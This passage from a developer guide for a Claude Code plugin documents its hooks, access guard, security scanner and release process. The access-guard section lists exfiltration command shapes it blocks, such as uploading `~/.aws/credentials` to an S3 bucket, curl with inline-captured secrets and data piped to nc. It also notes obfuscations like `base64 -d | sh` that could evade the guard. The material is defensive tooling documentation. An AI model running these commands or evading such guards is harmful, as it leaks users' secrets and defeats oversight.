   - `ENF-MEM-001` carries the routing half: lessons go to memory.md, never CLAUDE.md.
     It governs everything *Claude* writes but cannot touch the user typing `#`, which
     writes straight to CLAUDE.md with no hook in the path — say so in the README rather
     than pretending the routing is total. The rule sits at 485 of the 500-char mandatory
     ceiling, so anything added to it has to be paid for by trimming.
   - Opt-outs `CLAW_NO_CLAUDE_MD_CHECK`, `.clawness/claude-md-check-off`. `should_ask`
     called LAST, fails silent.
9. **Model-tier advisor** (`clawness/model_advisor.py`, stashed by `stack_detect`,
   surfaced by `claude_hook` on prompt 1): compares the session's model tier against
   what the opening task looks like and injects a note when they look mismatched.
   - **The model must be carried across two hook events.** ONLY `SessionStart`
     receives a `model` field (and the docs mark it optional — hence the
     `read_settings_model()` fallback); `UserPromptSubmit` never does. But at
     SessionStart there is no task yet, and codebase complexity is the wrong signal
     (a README edit in a huge repo is trivial). So `stack_detect` stashes the model
     via `session_state.record_model`, and prompt 1 of `claude_hook` reads it back.
     Don't "simplify" this into one hook — neither event has both halves.
   - **Evidence, not verdict.** The note reports the matched signals and explicitly
     licenses Claude to say nothing. The heuristic WILL misfire; letting Claude
     filter against the real task means a wrong guess usually dies before the user
     sees it. A hook asserting "switch to X" would surface every false positive.
   - **The thresholds are asymmetric on purpose.** An upgrade hint needs 2 signal
     groups. A downgrade needs 2 *and* zero upgrade signals *and* a short prompt,
     because a wrong downgrade is invisible harm — a shallower answer on hard work
     reads exactly like a good one — while a wrong upgrade costs visible money.
   - **opus and fable are both `TIER_TOP`.** There is no defensible ordering between
     them, so a top-tier session is never told to move.
   - Fails **silent**, not open (the opposite of the context watch): an unknown model
     or unreadable ledger means say nothing. Dedup is once per project per tier in
     `.clawness/model_advice.json`, so a tier change re-arms it. `CLAW_NO_MODEL_ADVISOR`.
   - `tests/model_advisor_cases.json` is its eval set, and the CI floor is **zero
     false positives** on routine prompts. Grow that file when tuning signals.

10. **Session security** (defense, not retrieval — independent of the engine):
   - `hooks/access_guard.py` (PreToolUse; logic in `clawness/guard.py`) classifies each
     Bash/Write/Edit/Read call → `allow`/`ask`/`deny`. A hook decision overrides the
     user's permission allowlist, so `ask` fires *even on "always-allowed" tools* — the
     answer to approval fatigue. **`deny` is a HARD block with no in-Claude override**
     (verified on the VS Code build — the user can't approve it inline; retrying re-fires),
     so reserve it for ~zero-legit-use / exfil-signature cases: cloud-metadata,
     catastrophic `rm -rf` (a filesystem root / home / a *system dir itself* — a delete
     DEEPER under a system dir is ASK, not deny), reading a local secret into a network
     call, uploading a local secret (incl. via a cloud CLI — `aws s3 cp ~/.aws/credentials
     s3://…`), and **inline-capture** exfil — `$(…)`/backtick output embedded in a data
     upload to a host absent from the codebase. **The exfil denies are evaluated UP FRONT
     (before any ASK tier) on purpose** — `_classify_bash` returns on first match, so a
     compound command (`rm -rf ~/x && curl -d "$(cat s)" https://absent/`) would otherwise
     let an early ASK clause mask a later deny; don't reorder them below the ASK checks.
     A shell `>`/`>>` redirect to a control file (`_bash_redirect_hits_control_file`) is
     also caught, since it bypasses the Write-tool gate. Crucially a
     bare token env var (`Bearer $API_TOKEN`) is NOT a deny signal — it's routine auth,
     so a token-authenticated POST to an internal host absent from committed source only
     ASKS (see `_INLINE_CAPTURE_RE` vs `_VAR_EXPANSION_RE`). **`ask`** (which DOES surface
     an approve dialog) covers the dual-use and scope cases: pipe-to-shell and
     `git push --force` (not `--force-with-lease`, allowed), writes outside the project
     root (temp/plan files exempt via `is_plan_file`), credential-shaped reads, named
     installs, deep-system-dir deletes, data piped into a raw socket (`… | nc`), **any**
     cloud-storage upload (`aws s3 cp`/`gsutil`/`az blob`), and a credential-named URL
     download. The `_deny` reason text must not tell the model to "proceed on
     confirmation" — it can't; it points to the real escape hatches (run it yourself /
     `CLAW_NO_ACCESS_GUARD=1`). **Data-bearing curl/scp egress is provenance-tiered**:
     `value_in_project` searches the destination host across the project's own text files
     — a bounded walk that EXCLUDES `.claude/` so a hijacked skill can't launder a host
     into "trusted", 15-min verdict cache — endogenous (in the repo) → ask, absent → ask
     (or deny for the inline-capture shape). Note a known host still ASKS for a data
     upload; provenance only flips the inline-capture case between deny and ask, so it can
     never buy a *silent* egress. **Cloud uploads are deliberately NOT provenance-downgraded
     to allow** — source is forgeable (a rogue postinstall or injected Write could plant a
     bucket name), so `aws s3 cp <secret> s3://planted-bucket` would be silent exfil; every
     cloud upload asks once per bucket instead. Asks once **per destination** per session:
     for egress the dedup key is the host/bucket (`_egress_targets`), not the exact command,
     so iterating upload payloads to one host asks once; an **out-of-project write keys on
     its parent DIRECTORY** (approve a location once — e.g. the `~/.claude` memory dir — and
     sibling writes there don't re-nag; a security-*control* file stays keyed per-file so
     blessing a dir can't cover a sibling kill switch); other tiers key on the path/command. Keys are sha256-hashed so raw command
     text never touches disk. **Two-phase**: PreToolUse records a target `pending`; a
     PostToolUse companion (same matcher) promotes it to `confirmed` only once the call
     actually completes AND the payload carries a `tool_response` (execution evidence —
     defense-in-depth so a declined call never settles even if a build fired PostToolUse
     for it), so a declined/abandoned ask re-asks on retry instead of going silent for the
     session. Ledger/cache writes are atomic (`atomic_write_text`, temp + `os.replace`) so
     concurrent sessions never read a torn file. Pure-logic core, fails open, `CLAW_NO_ACCESS_GUARD`.
   - `hooks/trust_ledger.py` (SessionStart; logic in `clawness/trust.py`) keeps TOFU
     fingerprints of skills/agents/commands/MCP servers in `.clawness/trust_ledger.json`
     and injects a note when one changed/appeared; `clawness audit-skills` scans those
     artifacts for injection tells. Fails open, `CLAW_NO_TRUST_LEDGER`.

11. **Deterministic security scan + findings ledger** (`clawness/scan.py` +
   `clawness/findings.py`, surfaced by `clawness scan` and the `/clawness:security-audit` skill):
   the discovery+memory halves of the security audit. **This is NOT a hook** — it runs
   from the CLI/skill, never per prompt.
   - **The premise is that LLM scan variance is in DISCOVERY, not judgment.** A model
     re-run 5-10 times wanders to different files and free-associates about risk, so a
     different subset surfaces each run; whether *this* line is exploitable is
     comparatively stable. So `scan.py` makes discovery deterministic — a regex/lexical
     sink+source finder (same DNA as `guard.py`/`audit-skills`) that returns the *same*
     sorted candidate list every run, reducing the LLM to adjudicating a fixed short
     list. That is the token win, and it is why the enumerator carries **zero** LLM cost.
   - **It is a tripwire, not a SAST engine** — the identical framing to the access guard,
     and it must stay in the docs so users don't over-trust it. It over-reports (a
     parameterised query that only *looks* concatenated) and is blind to cross-file taint,
     obfuscation, and logic flaws. The `confidence` field and the adjudication pass are
     what turn a candidate into a verdict; the red team is explicitly told to *also* hunt
     what the enumerator can't see.
   - **The id keys on (file, line, class, normalized-snippet)** so it is stable across
     runs on unchanged code and the ledger dedupes; it deliberately SHIFTS when the code
     moves, at which point `merge_scan` marks the old id `gone` and adds the new one. Don't
     "improve" this to a fuzzy/location-independent id — a moved sink genuinely needs
     re-adjudication, and `gone` preserves the old verdict if it was a true move-in-place.
   - **`merge_scan` never re-opens a human verdict.** A `confirmed`/`false-positive`/
     `fixed` that disappears becomes `gone` *remembering* its adjudication (`_adjudicated`),
     restored if the sink returns — so a fixed hole that a refactor reintroduces at the
     same line comes back as its prior verdict, not silently `new`, and a false-positive
     is never re-litigated. This is the whole point of the ledger: runs **accumulate**.
     `coverage().converged` (no live candidate still `new`) is the "you can stop" signal
     that replaces "scan 10 times and hope" — report it, don't invent a re-run count.
   - **`clawness scan` is report-only and NOT CI-gated**, exactly like `audit-rules`:
     every finding is a judgment call. `--fail-on <severity>` is the opt-in gate, and it
     fires only on UNRESOLVED findings (`new`/`reviewed`/`confirmed`) at/above the floor —
     a `false-positive` or `fixed` never fails CI. `--set <id> <status>` is the
     verdict-writeback the audit agents call (there is no separate write tool; the
     orchestrator runs the CLI). `--json` output excludes the ledger's timestamps so it is
     byte-identical run-to-run (a determinism test diffs two runs → empty).
   - **The ledger is gitignored by default** — it records *where the vulnerabilities are*,
     so unlike memory.md it must not be committed casually. It rides the existing
     `.clawness/*` ignore block with **no negation added**; the user can add one to share
     team triage if they accept that trade. (Earlier plan draft leaned committed-with-
     opt-out; the ship decision was gitignored-by-default.)
   - `/clawness:security-audit` is stateful and **auto-invoking** (strengthened `description`, same
     pattern as user-docs): it runs `scan` first, the red team adjudicates only `new`
     candidates and writes verdicts back, the blue team fixes and marks them, and it
     reports coverage. Auto-invocation only surfaces the offer — it still confirms before
     fanning out sub-agents (WF-SECURITY-AUDIT-001 / the suggested-action wording).
   - Known limits: the enumerator covers Python, JS/TS, Go, Java/Kotlin/Scala, Ruby, C#
     and PHP (the language sink blocks live at the tail of `_PATTERNS`, keyed by the
     `_GO`/`_RB`/`_JAVA`/`_CS`/`_PHP` ext groups and reusing the 10 `CLASS_META` classes —
     `_TAINT` carries each ecosystem's request idioms so the taint-gated classes fire);
     other langs are shallow. It is line-oriented (a cross-line sink is a miss);
     `broken-authz` is a low-confidence heuristic. **SARIF/SAST ingestion is built
     (1.16.0):** `ingest_sarif` folds any `*.sarif` under the project (bandit/semgrep/
     CodeQL output) in as extra candidates — auto-detected by presence, or `--sarif
     <path>`. External ids are re-keyed through `candidate_id` (never the tool's rule
     id, or the ledger's dedup/`gone` logic breaks) and every result maps onto a native
     `CLASS_META` class by CWE tag then ruleId keyword, falling to `sast-other` (which
     alone carries the tool's own cwe/severity). Merged through the SAME (file,line,
     class) dedup as native, native winning. SARIF is JSON, so this needs no new
     dependency and no SAST tool installed — output only. Fails open (returns [] on any
     error, a malformed `.sarif` is skipped), never raises.
   - **The skill RUNS installed scanners; the Python never does (1.19.0).**
     `/clawness:security-audit` writes SARIF to `.clawness/security/sast/` and passes it
     via `--sarif`, because `.clawness` is in `_SKIP_DIRS` and auto-detect would miss it.
     That location is deliberate: gitignored, so a vulnerability map is never committed
     by accident. Third-party security skills (Semgrep's, Cloudflare's, secureIO's) are
     NOT vendored. They update independently, they're the untrusted-instructions surface
     the trust ledger exists for, and none emits ingestible output except via SARIF.
     `WF-SAST-001` routes requests for them. Semgrep `--config auto` uploads the project
     URL, so the skill uses `p/default --metrics=off`.

## Key files
- `clawness/core.py` — engine (rules loader, tokenizer + `_CONCEPT_GROUPS`, BM25,
  TF-IDF, RRF, `Clawness` class, `rank_ids`, rendering).
- `clawness/memory.py` — project-memory parsing + ranking (`parse_memory`,
  `rank_lessons`, `render_memory_block`). Imports the primitives from `core`, so
  `core.render_memory_block` delegates via a *deferred* import to avoid a cycle.
- `clawness/cli.py` — `clawness` CLI: query, stats, lint, bench, eval, scan, init,
  plan, agents-md, audit-rules, audit-skills. **`scan` and `audit-rules` are
  report-only and NOT CI-gated**, unlike lint/eval: every check is a judgment call dressed as a number
  (an overlapping pair may be two correct rules; an unstamped rule may not need a
  stamp), so `--strict` is opt-in. Its `--overlap` uses the engine's own TF-IDF doc
  vectors, so "similar" means what the retriever means. `--max-age` deliberately has
  no default — an invented cadence gets argued with instead of acted on.
- `clawness/plan.py` — plan-gate logic (`gate_decision`, `is_plan_file`, session approval).
- `clawness/scan.py` — deterministic attack-surface enumerator (`enumerate_candidates`,
  `candidate_id`, `coverage_map`, `CLASS_META`) plus SARIF ingestion (`ingest_sarif`,
  `_parse_sarif_file`, `_sarif_class`). Pure regex/lexical over source files (Python, JS/TS,
  Go, Java/Kotlin/Scala, Ruby, C#, PHP), zero LLM, stable-sorted output; the discovery half
  of `/clawness:security-audit`. Modelled on `guard.py`'s classifier style — a **tripwire, not SAST**
  on its own, plus real SAST folded in when `*.sarif` is present. Opt-out `CLAW_NO_SCAN`.
- `clawness/findings.py` — findings/coverage ledger (`merge_scan`, `set_verdict`,
  `coverage`, `outstanding`, `load_findings`/`save_findings`). Keyed by candidate id at
  `.clawness/security/findings.json`; `merge_scan` NEVER re-opens a `confirmed`/
  `false-positive` (a disappeared sink goes `gone` remembering its verdict, restored if
  it returns). Pure merge logic, atomic writes via `plan.atomic_write_text`. **Gitignored
  by default** — it records where the vulns are, so it rides the existing `.clawness/*`
  ignore (no negation added). The convergence signal (`coverage().converged`) is what
  replaces "scan 10 times and hope".
- `clawness/guard.py` — access-guard logic (`classify_tool_call`, `value_in_project`, ask-ledger).
- `clawness/trust.py` — trust-ledger logic (`scan_artifacts`, `diff_ledger`, `scan_injection_tells`).
- `clawness/session_state.py` — per-session prompt-count/memory-mtime tracking for
  session-aware re-injection (`bump_prompt_count`, `memory_changed`, `should_show_full`),
  plus context-watch state (`context_snapshot`, `should_alert_context`).
- `clawness/context_watch.py` — context-pressure watch (`read_context_tokens`,
  `infer_limit`, `compaction_line`, `assess`, `render_alert`, `find_transcript`).
  Settings reads (`model`, `autoCompactWindow`, `autoCompactEnabled`) all go through
  `model_advisor.read_setting`, one source of truth for Claude Code's settings files.
- `clawness/compaction.py` — learned compaction points (`scan_history`, `scan_file`,
  `learned_hard_point`); cache at `<config>/clawness/compaction.json`. Run by the
  async `hooks/compaction_scan.py`, read per prompt by `compaction_line`.
- `clawness/model_advisor.py` — model-tier advice (`normalize_tier`, `assess`,
  `should_advise`, `render_advice`, `read_settings_model`).
- `clawness/sast.py` — SAST readiness for the suggested-actions line (`installed_scanners`,
  `should_offer`, `sast_line`). `which` runs only on prompts that already look like a
  security request; offers ONE install (Semgrep) once per project via `.clawness/sast.json`,
  and always names the fallback (the audit on `clawness scan`). Opt-out `CLAW_NO_SAST_OFFER`.
- `clawness/upgrade.py` — new-coverage-on-upgrade note (`available_domains`,
  `newly_covered`, `check_upgrade`, `render_note`). Ledger `.clawness/version.json`
  keyed on the Clawness version; called only from `stack_detect` (SessionStart).
- `clawness/staleness.py` — version stamps (`parse_range`, `is_above_ceiling`,
  `is_armed`, `stale_rules`, `summarize`, `unasked`, `render_note`,
  `WATCHED_LABELS`). Imports `VERSION_WATCH_*` from `init` — one source of truth for
  the join labels. Called only from `stack_detect` (SessionStart), never per prompt.
- `clawness/handoff.py` — session handoff (`find_handoff`, `render_handoff_note`,
  `describe_age`, `HANDOFF_TEMPLATE`).
- `hooks/` — runtime hooks (`claude_hook`, `compress_output`, `plan_gate`, `access_guard`,
  `trust_ledger`, `git_check`, `memory_init`, `handoff_check`, `handoff_autostart`, `stack_detect`,
  `changelog_check`, `claude_md_check`, `ensure_deps`) + setup helpers
  (`setup_settings/agents/skills` —
  manual install only). `hooks/_hookutil.py` is shared plumbing (UTF-8 stdio pinned at
  import, `read_payload`, `session_cwd`, `git_root`, `project_root`) — imported, never
  registered. Every SessionStart note hook uses it; `git_check` keeps its own *downward*
  tree scan because "is git used anywhere relevant?" is a different question from
  `git_root`'s upward walk.
- `rules/<domain>/*.yml` — the corpus (236 rules / 32 domains; `_mandatory/` = always-on).
  `claude-code/` (`CC-*`) is building Claude Code plugins/hooks/skills, stack-gated and
  detected from `.claude-plugin/*.json`, `hooks/hooks.json` or a `SKILL.md` — never
  from `.claude/`, which every project using Claude Code has.
  Beyond the language domains: `llm/` (building with models — stack-gated, detected from
  anthropic/openai/langchain deps), `ml/` (training/evaluating your OWN models — leakage,
  CV, calibration — stack-gated on modelling libs sklearn/xgboost/torch/statsmodels, so it
  fires for any model-training codebase, science or not; note its rule ids use the `MLD-`
  prefix because `matlab/` owns `ML-`), `science/` and `research/` (physics/maths/engineering
  practice and research method — **cross-cutting on purpose**, since a researcher often
  works in a bare or LaTeX-only directory where gating would silence them), plus
  `reliability/`, `testing/` and `ci/`. `cfd/`, `julia/`, `fortran/`, `matlab/` and `r/`
  are stack-gated AND take the narrow floor — see `_NARROW_STACK_DOMAINS` below.
  `astro/` is an ordinary off-stack-tier web domain, detected from `astro.config.*` or
  the `astro` dependency; that detector also implies `css`, because scoped `<style>`
  blocks inside a component file are a large share of how CSS is written in that stack
  and no filename glob can see them (the same will hold for Vue/Svelte if they land).
  `vuln-research/` (`VR-*`) is hunting in someone ELSE's code toward private disclosure:
  containment, scope, variant analysis, dedupe, PoC, CVSS, disclosure. It is topical
  (`_TOPICAL_DOMAINS`), not stack-gated — the target repo's stack says nothing about
  the activity — and must stay apart from `security/`, which is about writing your own
  code safely: at the base floor `VR-CLONE-001` ("treat the repo as hostile") fired on
  "clone the repo and set up the dev environment". Keep its triggers to research
  vocabulary; "repo", "install" and "report" alone are everyday words.
- `agents/*.md`, `skills/<name>/SKILL.md` — auto-discovered by the plugin. `skills/user-docs`
  authors user/developer documentation from a codebase scan (Diátaxis + brevity,
  approval-gated writes); `skills/security-audit` runs the stateful security audit (see §11);
  `skills/vuln-hunt` reuses its scan + ledger + red team on third-party code, swapping the
  blue team's fix for a suggested patch, and `skills/vuln-report` writes the disclosure.
  `suggest_actions` offers vuln-hunt INSTEAD of security-audit on a hunting prompt — the
  two end differently (private disclosure vs. a fix), so offering both contradicts.
  **Four rules name a skill** — `GEN-USERDOCS-001` names `/clawness:user-docs`,
  `WF-SECURITY-AUDIT-001` names `/clawness:security-audit`, `VR-CLONE-001` names
  `/clawness:vuln-hunt` and `VR-DISCLOSE-001` names `/clawness:vuln-report` — a small deliberate pattern that
  lightly couples those rules to the skill inventory; each rule's substance is its
  standard, which stands even if the skill is renamed.
- `.claude-plugin/{plugin.json,marketplace.json}` — plugin + marketplace manifests.
- `tests/ground_truth.json` — labeled eval queries (grow it when adding rule areas).
- `tests/test_cli.py` — drives the `clawness` CLI as a subprocess. It exists because
  `lint` and `eval` gate CI, so what matters is that they exit **non-zero** on bad
  input, which is invisible when you call `cmd_lint`/`cmd_eval` directly. It's also
  the only test that reaches the narrow off-stack tier without a live hook, via
  `query --stack`.

## Design decisions (don't undo without reading these)
- **Lexical + concept retrieval only.** model2vec/semantic was removed in 0.3.0:
  a per-prompt hook is a fresh process every turn, so the model reloaded each time
  (blew the hook timeout), and it scored no better than lexical on the eval. The
  **concept dictionary (`_CONCEPT_GROUPS`) is our "semantic"** — enrich *that* for
  better recall, never add a model to the hot path.
- **Hook commands use a portable interpreter picker** `for p in python3 python py; …`
  (Windows has no `python3`; Claude runs hooks via a POSIX shell). Same picker in
  `plugin.json` and what `setup_settings.py` writes.
  - **The trailing `; exit 0` on every hook command is load-bearing (1.9.0).** With
    no interpreter on PATH every `command -v` fails, the `&&` short-circuits, and
    the loop's status is the last failed test — **exit 1, with empty stdout and
    stderr**. Claude Code treats a non-zero, non-2 exit as a *non-blocking* error
    (only 2 blocks) and shows a `hook error` notice plus the first line of stderr:
    so the user got an unexplained error on every session start, every prompt and
    every gated tool call, while the plan gate and access guard sat inert and
    `ensure_deps` never ran — meaning not even a `bootstrap.log` to diagnose from.
    Skills and agents keep working (they're markdown), so the plugin looks *partly*
    alive, which is what makes it hard to diagnose.
  - **Exactly ONE registration echoes `NO_PYTHON_NOTICE`** (`git_check`, the first
    non-async SessionStart hook). SessionStart stdout becomes context, so that is
    what actually reaches the user; putting it on all eight would repeat it eight
    times. The constant lives in `setup_settings.py` and is mirrored into
    `plugin.json`, with `tests/test_setup_settings.py` asserting they agree and
    driving the real command string through a real shell with `PATH=""` (`command
    -v` and `echo` are builtins, so an empty PATH removes every interpreter without
    breaking the test).
  - **It cannot rescue the Windows Store stub case.** On a Windows box with no
    Python, the App Execution Aliases put a `python.exe`/`python3.exe` shim on
    PATH; `command -v` *succeeds*, and a failed `exec` exits the shell, so nothing
    after `done` runs. Untested — needs a clean Windows VM. If that shim ever exits
    0 on SessionStart/UserPromptSubmit, its "install from the Microsoft Store"
    message gets injected as if it were our rules block.
- **Plan gate rides native plan mode, and PROMPTS — never hard-blocks.** `PreToolUse`
  emits `ask` (not `deny`) for edits until approval is recorded for the session, so an
  unapproved session is nudged with a native approve dialog, never trapped. Approval is
  recorded on `PostToolUse` for ExitPlanMode (native plan approval) OR for the first
  completed write (the user approved the ask — gated on a `tool_response` so a declined
  ask never settles), so the prompt fires at most once per session. It used to `deny`,
  which on the VS Code build has no in-Claude override and pointed users at `clawness plan
  approve` — a CLI the plugin path doesn't install, stranding them; `ask` has a working
  Yes button, so that trap is gone. **Plan-file writes (`<config>/plans/`) are exempt**
  (`is_plan_file`) — gating them is a catch-22. Fails open on any error.
- **The gate has NO per-project off switch, and must never regain one (1.5.0).** It had
  two — `clawness plan off` (`plan_gate.enabled:false` in `<project>/.clawness/config.json`)
  and `clawness plan approve` (`status:approved` in `plan.json`, "until reset"). Both were
  permanent, silent, and project-local, and a plugin install doesn't ship the CLI that
  undoes them. This repo's own gate sat off for a month before anyone noticed, which is the
  one failure a process keeper cannot have: **an absent prompt is indistinguishable from a
  working one**, so nothing ever surfaces the mistake. Both are gone, along with
  `load_config`/`save_config`/`approve`/`reset`/`manually_approved` and `plan.json`.
  `gate_enabled` now reads only `CLAW_NO_PLAN_GATE` (dies with the shell) and
  `plan_gate.enabled:false` in `<config>/clawness/config.json` (global, so it can't be a
  thing you forgot about in one repo). It still takes `root` for call-site symmetry —
  don't "restore" a project lookup behind it. Only an explicit `false` disables; a corrupt
  or partial config leaves the gate ON, failing toward the prompt rather than toward
  silence. A stale pre-1.5.0 `config.json`/`plan.json` left in a project is inert by
  design and `tests/test_semantic_and_plan.py` pins that. The global config is registered
  as a guard control file (`_is_global_plan_config`) — it lives outside the project, so
  without that it would key on its parent DIRECTORY and one earlier approved write in
  `~/.claude/clawness/` would let a later write silently disable the gate. It's matched by
  exact path, not "a dir named clawness", because this repo's own checkout is one.
- **Headless and interactive read the SAME signal, `permission_mode` off the hook
  payload — there is no separate "are we headless" branch (1.5.0).** `claude -p` still
  plans: `--permission-mode plan` behaves exactly like Shift+Tab, clearing the gate on
  ExitPlanMode through the identical `record_session_approval` path. What changes is
  only the modes that mean "edit without asking me" were already chosen up front —
  `acceptEdits`/`dontAsk`/`bypassPermissions` (`PREAUTHORIZED_MODES` in
  `plan.py`) — where re-asking isn't a second safeguard, it's the same question twice:
  interactively the harness auto-answers it before a human sees it, headlessly there is
  no human to answer it, so the only effect of asking anyway is stalling a run the user
  explicitly configured to be unattended. `default`/`plan`/`auto` are live questions in
  both contexts and always gate. **`auto` left the set in 1.19.0 and must not return:**
  since Claude Code 2.1.283 it is the built-in *starting* mode, so it records no choice,
  and exempting it silenced the gate for nearly every session. A hook `ask` still
  reaches the human in auto mode, so the intended flow is "plan, approve once, then auto
  runs freely". Cost: a `claude -p` that starts in auto (third-party providers, 2.1.286)
  needs `acceptEdits` or `CLAW_NO_PLAN_GATE=1` to run unattended; since 2.1.302 `claude -p`
  and SDK runs start in `default` instead, which gates the same way. An unrecognized or missing `permission_mode` (older Claude
  Code build, unexpected value) falls through to asking — same fail-toward-prompt
  direction as the rest of the gate. Don't build a `--headless`/env-detection heuristic
  here: the harness already tells you the thing you'd be inferring.
- **Every shipped agent inherits the session model — no `model:` pin, ever.**
  Subagent `model:` defaults to `inherit`, so pinning it is an ACTIVE override of the
  user's choice. Until 1.4.0 all seven pinned `sonnet`, so an Opus user's
  `/clawness:security-audit` silently ran a tier below what they picked. 1.4.0 freed
  the judgment agents but kept `sonnet` on `test-writer`/`perf-auditor`/`refactor-advisor`
  as a cost saving; that broke differently on a gateway serving a non-Claude model
  (GLM via OpenRouter): the alias resolves through `ANTHROPIC_DEFAULT_SONNET_MODEL`,
  and unset it sends that work to Claude Sonnet, a model the user never chose. All
  three inherit now. Frontmatter can't be conditional on the backend, so there is no
  "pin on Anthropic, inherit elsewhere"; a user who wants cheaper mechanical agents
  sets `CLAUDE_CODE_SUBAGENT_MODEL`. **Never hardcode `opus`/`fable` either** — same
  error pointed the other way. `tests/test_agents.py` pins this.
  `effort:`/`maxTurns:` are unrelated and stay.
- **`.clawness/rules/` overrides by id, and the asymmetry with mandatory is
  deliberate (1.9.0).** `add_rules` used to be a pure append, so a project rule and
  the global rule it meant to override both entered the corpus and competed on
  lexical score — the stale global copy won a query naming the newer version, with no
  error and no warning. `_replace_by_id` now replaces a ranked rule in place
  (position preserved, so merge order can't perturb ranking). **Mandatory rules still
  append.** `.clawness/rules/` is project-local content — exactly the untrusted
  surface ENF-SEC-006 is about — so under replacement a cloned repo shipping
  `_mandatory/ENF-SEC-006.yml` would silently remove the real one from every turn.
  Appending leaves the genuine rule rendering next to a visible impostor. The feature
  that needed replacement is ranked version overrides, which this costs nothing.
- **Token efficiency:** mandatory rules render compact (id+RULE only); `CLAW_VERBOSE`
  / `CLAW_COMPACT` toggle. Keep the per-turn block lean. Because `when:` doesn't render,
  **a mandatory RULE must carry its own scope and reason** ("When building login…",
  "Credential files outside the project…") — current models take an unscoped
  "never"/"every" as absolute on every prompt (1.23.0 rescoped six rules for this).
  Likewise no blanket "check first"/"verify before claiming": it buys over-verification.
- **Two install paths:** plugin (hooks declared in `plugin.json`, loaded from cache)
  vs manual (`install.sh`/`install.ps1` → editable `pip install` + `setup_settings.py`
  writes hooks to `settings.json`). The plugin path does NOT install the `clawness`
  CLI — plugin users verify via `/clawness:status`.
- **Skills reach the bundled CLI through a stashed wrapper, NOT `${CLAUDE_PLUGIN_ROOT}`
  (1.10.1).** That env var resolves only in hook/MCP *JSON* config — in a skill's Bash
  it is EMPTY (upstream anthropics/claude-code#9354, still open), and the plugin never
  pip-installs `clawness` (only pyyaml), so a skill's `python -m clawness.cli` raises
  `ModuleNotFoundError` from any real project dir. `ensure_deps.stash_cli_wrapper()`
  (SessionStart) self-locates the plugin root via `Path(__file__).parent.parent` — the
  same idiom the hooks use to import `clawness` — and writes `clawness-cli.sh` (plugin
  root baked onto `PYTHONPATH`, as `as_posix()` so the sh string needs no backslash
  escaping and Windows Python still accepts it) to `<config>/clawness/` for **every**
  Claude config dir. The four CLI-using skills (`status`, `refresh`, `claude-md`,
  `audit-rules`) call `bash "$CLAW"` where `CLAW=${CLAUDE_CONFIG_DIR:-$HOME/.claude}/clawness/clawness-cli.sh`.
  Rewritten every session, so a plugin update that relocates the install dir self-heals
  before any skill runs. It uses its own inline `_config_dirs()` (mirroring
  `plan._claude_config_dirs`) rather than importing it — this bootstrap runs before
  pyyaml, hence before `clawness` (whose `__init__` imports core→yaml) is importable,
  and its contract is to have no import that can fail on a fresh install. The regression
  test that actually catches the bug runs the *generated* wrapper from a non-checkout
  cwd (`tests/test_ensure_deps.py`); the maintainer's editable checkout on `sys.path`
  masks it otherwise — the same maintainer-vs-user blind spot that let it ship.
  **Launcher first, wrapper as fallback (1.19.0).** #9354 closed in Aug 2026: Claude
  Code now substitutes `${CLAUDE_PLUGIN_ROOT}` in a SKILL.md *body* at load (the Bash
  tool's environment still lacks it). Skills now try the static
  `scripts/clawness-cli.sh` (self-locates the root; `pwd -W` so Git Bash hands
  Windows Python `C:/…`, not `/c/…`), and `[ -f "$CLAW" ] ||` falls back to the wrapper.
  The minimum version that substitutes is unknown, and an unsubstituted reference
  expands to "" in Bash, so **keep the fallback and keep `stash_cli_wrapper`** until
  that version is established and old enough to drop. `*.sh` is pinned `eol=lf`: a
  CRLF checkout breaks the launcher. `tests/test_cli_launcher.py` pins both branches.
- **Naming:** package `clawness`, env vars `CLAW_*`, project dir `.clawness/`. (The
  `infinri/Writ` mentions in README and CHANGELOG are upstream credit / historical
  record — leave those. Everywhere else was renamed to Clawness; `install.ps1` keeps a
  `-WritDir` alias for back-compat only.)
- **The access guard is a harm-reduction tripwire, not a security boundary.** It is
  regex/heuristics over tool inputs the agent controls, so a determined adversary can
  obfuscate around it (`| base64 -d | sh`, download-then-exec, `python -c`, token
  munging). It exists to catch *honest mistakes and low-effort/​injected attacks* and
  to break approval-fatigue autopilot — not to sandbox a hostile agent. The real
  boundary is the deferred devcontainer + egress allowlist; keep that framing in the
  docs so users don't over-trust it. **Design rule: never nag normal dev work.**
  In-project secret reads and hardcoded/​endogenous values are allowed silently; only
  reaching for secrets *outside* the project, *sending* data to a host absent from the
  codebase, or editing the guard's own kill-switch files (`_is_control_file`) trips a
  prompt. When tightening detection, widen DENY conservatively (a false deny blocks
  real work) and prefer ASK.

## Dev workflow
- Test: `python -m pytest tests/` (set `CLAW_NO_PLAN_GATE=1` if the gate blocks your
  edits in this repo — but **unset it before running the suite**, since the plan-gate
  tests assert the gate is on and will fail with it disabled).
- Rules: `clawness lint` (rejects missing fields **and vague phrasing**),
  `clawness eval --floor-mrr 0.85 --floor-hit 0.95 --floor-acc1 0.97` (CI-gated).
  Recall saturated at 1.000 and could no longer fail, so the eval also scores
  accuracy@1 and fails on any `reject` leak or noisy `expect: []` case. Floors are
  set at the measured value so they ratchet. Grow `reject`/silent cases when a leak
  is found; `_explain_away` is inert without a stack, so a reject case needs `stack`.
  `clawness stats`, `clawness bench`.
- CI (`.github/workflows/ci.yml`) runs lint + tests + eval across ubuntu/macOS/windows × py3.10–3.14.

## Releasing
- **`marketplace.json` sets `"source": "./"`, so a push to `main` IS a release.** Users
  get whatever `main` holds on their next `claude plugin update` — the tag and GitHub
  release are markers for humans, not the delivery mechanism. Consequence: `main` must
  never sit ahead of the version it declares. Anything that changes shipped *behaviour*
  (rules, hooks, code, manifest copy) needs a version bump in the same push, or the work
  belongs on a branch until you're ready to release. Pure docs polish (README/CHANGELOG
  wording, typo fixes) is exempt: it changes nothing users run, and forcing a release for
  it is noise. Bump when the docs describe a new or changed feature, not when they just
  read better.
- **Every version in CHANGELOG.md gets exactly one tag and one GitHub release.** Don't
  leave an entry untagged, and don't stack several unreleased bumps — collapse the
  batch into one version instead. (v1.2.0 shipped that way: three features, one minor.)
- The sequence: bump the four version places → CHANGELOG entry → `pytest` + `clawness
  lint` + `clawness eval` → commit → `git tag -a vX.Y.Z` → push `main` and the tag →
  `gh release create vX.Y.Z --notes-file <extracted CHANGELOG entry>`. Verify with
  `git rev-list -n1 vX.Y.Z` against `origin/main` and
  `git show vX.Y.Z:clawness/__init__.py`.
- Publishing is outward-facing — confirm the release shape with the user before pushing
  a tag or creating a release.

## Gotchas
- **Always pass `encoding="utf-8"` on file I/O and stdin/stdout.** The corpus uses
  em-dashes/smart-quotes; bare `open()`/`read_text()`/`sys.stdin` default to cp1252
